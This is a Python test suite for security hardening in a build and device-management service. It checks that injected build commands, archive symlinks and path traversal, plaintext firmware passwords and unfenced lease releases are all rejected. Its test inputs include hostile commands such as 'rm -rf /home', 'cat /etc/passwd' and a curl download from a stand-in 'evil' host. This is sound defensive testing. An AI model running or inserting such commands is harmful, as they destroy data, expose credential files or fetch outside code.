"""Security boundary tests verifying the P0/P1 hardening audit.

Covers:
- Build command injection prevention (choices + pattern enforcement)
- Archive post-extraction safety for rar/7z bypass
- Firmware password encryption at rest
- Worker SQLite WAL + busy_timeout
- Device claim releases that must prove the lease is still current
"""

from __future__ import annotations

import ast
import os
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

import pytest

from features.build.executor import (
    BuildExecutionError,
    build_command_from_template,
)
from foundation.proc.command_result import CommandResult


# ---------------------------------------------------------------------------
# P0: Build command injection prevention
# ---------------------------------------------------------------------------

class TestBuildCommandInjectionPrevention(unittest.TestCase):
    """Verify that build_command choices + pattern reject arbitrary commands."""

    def _template(self, **overrides):
        schema = {
            "build_command": {
                "type": "string",
                "default": "./build.sh -J 8",
                "validation": "trusted_shell_fragment",
                # fullmatch 语义：pattern 必须覆盖整个值（允许 build.sh 的
                # 安全参数字符，拒绝 "; rm -rf /" 等元字符）。
                "pattern": r"\./build\.sh [A-Za-z0-9 ._/-]*",
                "choices": ["./build.sh -J 8", "./build.sh -J 16"],
            }
        }
        schema.update(overrides)
        return {
            "command": "{build_command}",
            "workspace": "/srv/build",
            "parameters_schema": schema,
        }

    def test_arbitrary_executable_rejected_by_choices(self):
        """A command like 'cat /etc/passwd' must be rejected."""
        with pytest.raises(BuildExecutionError, match="invalid choice"):
            build_command_from_template(
                self._template(),
                {"workspace_root": "/srv"},
                {"build_command": "cat /etc/passwd"},
            )

    def test_arbitrary_executable_rejected_by_pattern(self):
        """Even a choice-adjacent value not matching the pattern is rejected."""
        with pytest.raises(BuildExecutionError, match=r"invalid (choice|format)"):
            build_command_from_template(
                self._template(),
                {"workspace_root": "/srv"},
                {"build_command": "/bin/sh -c evil"},
            )

    def test_default_command_passes_validation(self):
        """The default build_command should pass all checks."""
        prepared = build_command_from_template(
            self._template(),
            {"workspace_root": "/srv"},
            {},
        )
        self.assertEqual(prepared.command, "./build.sh -J 8")

    def test_valid_choice_passes_validation(self):
        """A whitelisted choice should be accepted."""
        prepared = build_command_from_template(
            self._template(),
            {"workspace_root": "/srv"},
            {"build_command": "./build.sh -J 16"},
        )
        self.assertEqual(prepared.command, "./build.sh -J 16")

    def test_rm_rf_rejected(self):
        """rm -rf commands must be rejected."""
        with self.assertRaises(BuildExecutionError):
            build_command_from_template(
                self._template(),
                {"workspace_root": "/srv"},
                {"build_command": "rm -rf /home"},
            )

    def test_curl_download_rejected(self):
        """curl-based exfiltration must be rejected."""
        with self.assertRaises(BuildExecutionError):
            build_command_from_template(
                self._template(),
                {"workspace_root": "/srv"},
                {"build_command": "curl http://evil/x -o /tmp/x"},
            )

    def test_integer_validation_enforced(self):
        """The new integer validation type enforces numeric + range."""
        schema = {
            "jobs": {
                "type": "string",
                "default": "8",
                "validation": "integer",
                "min": 1,
                "max": 64,
            }
        }
        template = {
            "command": "./build.sh -J {jobs}",
            "workspace": "/srv/build",
            "parameters_schema": schema,
        }
        # Valid integer
        prepared = build_command_from_template(template, {"workspace_root": "/srv"}, {"jobs": "16"})
        self.assertEqual(prepared.command, "./build.sh -J 16")

        # Non-integer rejected
        with pytest.raises(BuildExecutionError, match="must be an integer"):
            build_command_from_template(template, {"workspace_root": "/srv"}, {"jobs": "abc"})

        # Below minimum rejected
        with pytest.raises(BuildExecutionError, match="below minimum"):
            build_command_from_template(template, {"workspace_root": "/srv"}, {"jobs": "0"})

        # Above maximum rejected
        with pytest.raises(BuildExecutionError, match="above maximum"):
            build_command_from_template(template, {"workspace_root": "/srv"}, {"jobs": "999"})


# ---------------------------------------------------------------------------
# P1: Archive post-extraction safety
# ---------------------------------------------------------------------------

class TestArchivePostExtractionSafety(unittest.TestCase):
    """Verify _enforce_post_extraction_safety catches rar/7z bypass threats."""

    def test_symlink_rejected_after_extraction(self):
        from features.reports.archive import _enforce_post_extraction_safety

        with tempfile.TemporaryDirectory() as tmp:
            target = Path(tmp) / "link.txt"
            os.symlink("/etc/passwd", target)
            with pytest.raises(ValueError, match="符号链接"):
                _enforce_post_extraction_safety(tmp)

    def test_unrelated_file_outside_directory_is_not_scanned(self):
        from features.reports.archive import _enforce_post_extraction_safety

        with tempfile.TemporaryDirectory() as tmp:
            outside = Path(tmp).parent / f"escape_{os.getpid()}.txt"
            try:
                outside.write_text("escaped")
                (Path(tmp) / "safe.txt").write_text("ok")
                _enforce_post_extraction_safety(tmp)
            finally:
                outside.unlink(missing_ok=True)

    def test_file_count_limit_enforced(self):
        from features.reports.archive import _enforce_post_extraction_safety

        with (
            tempfile.TemporaryDirectory() as tmp,
            patch("foundation.storage.archives.MAX_ARCHIVE_FILES", 5),
        ):
            # Create more files than MAX_ARCHIVE_FILES (capped at a small
            # number for test speed)
            for i in range(6):
                (Path(tmp) / f"f{i}.txt").write_text("x")
            with pytest.raises(ValueError, match="文件数量"):
                _enforce_post_extraction_safety(tmp)

    def test_symlink_directory_rejected_after_extraction(self):
        from features.reports.archive import _enforce_post_extraction_safety

        with tempfile.TemporaryDirectory() as tmp:
            os.symlink("/etc", Path(tmp) / "linked-directory")
            with pytest.raises(ValueError, match="符号链接"):
                _enforce_post_extraction_safety(tmp)

    @unittest.skipUnless(hasattr(os, "mkfifo"), "FIFO files are not supported")
    def test_fifo_rejected_after_extraction(self):
        from features.reports.archive import _enforce_post_extraction_safety

        with tempfile.TemporaryDirectory() as tmp:
            os.mkfifo(Path(tmp) / "pipe")
            with pytest.raises(ValueError, match="特殊文件"):
                _enforce_post_extraction_safety(tmp)

    def test_clean_directory_passes(self):
        from features.reports.archive import _enforce_post_extraction_safety

        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "result.xml").write_text("<results/>")
            (Path(tmp) / "log.txt").write_text("hello")
            # Should not raise
            _enforce_post_extraction_safety(tmp)

    def test_7z_path_traversal_is_rejected_before_extraction(self):
        from features.reports.archive import _preflight_system_archive

        listing = "7-Zip\n----------\nPath = ../escaped.txt\nSize = 1\n"
        with (
            tempfile.TemporaryDirectory() as tmp,
            patch(
                "foundation.storage.archives.run_checked_command",
                return_value=CommandResult(code=0, stdout=listing),
            ) as run,
            pytest.raises(ValueError, match="不安全路径"),
        ):
            _preflight_system_archive("report.7z", tmp, "7z")
        self.assertEqual(run.call_count, 1)

    def test_7z_declared_expansion_size_is_bounded_before_extraction(self):
        from features.reports.archive import _preflight_system_archive

        listing = "7-Zip\n----------\nPath = result.xml\nSize = 6\n"
        with (
            tempfile.TemporaryDirectory() as tmp,
            patch("foundation.storage.archives.MAX_ARCHIVE_EXPANDED_BYTES", 5),
            patch(
                "foundation.storage.archives.run_checked_command",
                return_value=CommandResult(code=0, stdout=listing),
            ),
            pytest.raises(ValueError, match="展开大小"),
        ):
            _preflight_system_archive("report.7z", tmp, "7z")


# ---------------------------------------------------------------------------
# P1: Firmware password encryption at rest
# ---------------------------------------------------------------------------

class TestFirmwarePasswordEncryption(unittest.TestCase):
    """Verify firmware share passwords are encrypted, not plaintext."""

    def test_record_password_decrypts_encrypted_field(self):
        from cryptography.fernet import Fernet

        from features.firmware.shares_api import _record_password

        key = Fernet.generate_key()
        with patch.dict(os.environ, {"GMS_SECRET_KEY": key.decode("ascii")}):
            from foundation.security.secrets import encrypt_secret

            encrypted = encrypt_secret("my-secret-password")
            record = {"password_encrypted": encrypted}
            self.assertEqual(_record_password(record), "my-secret-password")

    def test_record_password_reads_legacy_plaintext(self):
        from features.firmware.shares_api import _record_password

        record = {"password": "legacy-password"}
        self.assertEqual(_record_password(record), "legacy-password")

    def test_record_password_returns_none_when_no_password(self):
        from features.firmware.shares_api import _record_password

        self.assertIsNone(_record_password({}))

    def test_encrypted_password_not_in_public_record(self):
        from features.firmware.shares_api import _public_record

        record = {
            "id": "test-id",
            "name": "test.img",
            "password_encrypted": "gAAAAAB...",
            "password": "should-not-appear",
        }
        public = _public_record(record)
        self.assertNotIn("password", public)
        self.assertNotIn("password_encrypted", public)
        self.assertTrue(public["has_password"])


# ---------------------------------------------------------------------------
# P1: Worker SQLite WAL + busy_timeout
# ---------------------------------------------------------------------------

class TestWorkerSqliteHardening(unittest.TestCase):
    """Verify Worker SQLite connection uses WAL and busy_timeout."""

    def test_worker_connect_sets_wal_and_busy_timeout(self):
        from worker.config import WorkerConfig
        from worker.runtime import WorkerRuntime

        with tempfile.TemporaryDirectory() as tmp:
            runtime = WorkerRuntime(WorkerConfig(
                controller_url='https://controller.invalid', worker_id='test-worker',
                token='synthetic-test-token', data_root=Path(tmp),
            ))

            conn = runtime.connect()
            try:
                journal = conn.execute("PRAGMA journal_mode").fetchone()[0]
                busy = conn.execute("PRAGMA busy_timeout").fetchone()[0]
                fk = conn.execute("PRAGMA foreign_keys").fetchone()[0]
                self.assertEqual(journal.lower(), "wal")
                self.assertEqual(busy, 30000)
                self.assertEqual(fk, 1)
            finally:
                conn.close()

    def test_foundation_connect_sqlite_sets_wal(self):
        from foundation.storage.database import connect_sqlite

        with tempfile.TemporaryDirectory() as tmp:
            db_path = Path(tmp) / "test.sqlite3"
            with connect_sqlite(db_path) as conn:
                journal = conn.execute("PRAGMA journal_mode").fetchone()[0]
                busy = conn.execute("PRAGMA busy_timeout").fetchone()[0]
                self.assertEqual(journal.lower(), "wal")
                self.assertEqual(busy, 30000)


# ---------------------------------------------------------------------------
# P0: device claim release must be fenced against the current lease
# ---------------------------------------------------------------------------

ROOT = Path(__file__).resolve().parents[2]
FENCED_RELEASE_METHODS = frozenset({
    "release_lease_if_current",
    "release_operation_if_current",
    "release_source_if_current",
})


class TestDeviceClaimReleaseFencing(unittest.TestCase):
    """A late callback may only release the lease it can still prove it holds.

    ``DeviceClaimRegistry.release(source_id=...)`` matches on the source alone,
    so a stale timer that fires after a takeover would release the successor's
    claim. Production paths must use the ``*_if_current`` variants, which
    compare device key, lease id, generation and source in one transaction.
    """

    def _claim_release_calls(self):
        offenders = []
        for base in ("features", "foundation", "worker"):
            for path in (ROOT / base).rglob("*.py"):
                relative = path.relative_to(ROOT).as_posix()
                if "/tests/" in relative or "__pycache__" in relative:
                    continue
                if relative == "foundation/devices/claims.py":
                    continue  # the registry defines both the checked and raw forms
                for node in ast.walk(ast.parse(path.read_text(encoding="utf-8"))):
                    if not isinstance(node, ast.Call):
                        continue
                    func = node.func
                    if not isinstance(func, ast.Attribute):
                        continue
                    if func.attr not in {"release", "force_release"}:
                        continue
                    receiver = func.value
                    name = receiver.attr if isinstance(receiver, ast.Attribute) else getattr(receiver, "id", "")
                    if name not in {"claims", "registry", "claim_registry"}:
                        continue
                    if func.attr == "force_release" and any(
                        keyword.arg == "expected_claim" for keyword in node.keywords
                    ):
                        # An operator release may force a claim only while the
                        # observed claim it checked is still the active one.
                        continue
                    offenders.append((relative, node.lineno, func.attr))
        return offenders

    def test_production_never_releases_a_claim_by_source_alone(self):
        self.assertEqual(self._claim_release_calls(), [])

    def test_fenced_release_variants_exist(self):
        from foundation.devices.claims import DeviceClaimRegistry

        for name in sorted(FENCED_RELEASE_METHODS):
            with self.subTest(name=name):
                self.assertTrue(callable(getattr(DeviceClaimRegistry, name, None)))


if __name__ == "__main__":
    unittest.main()
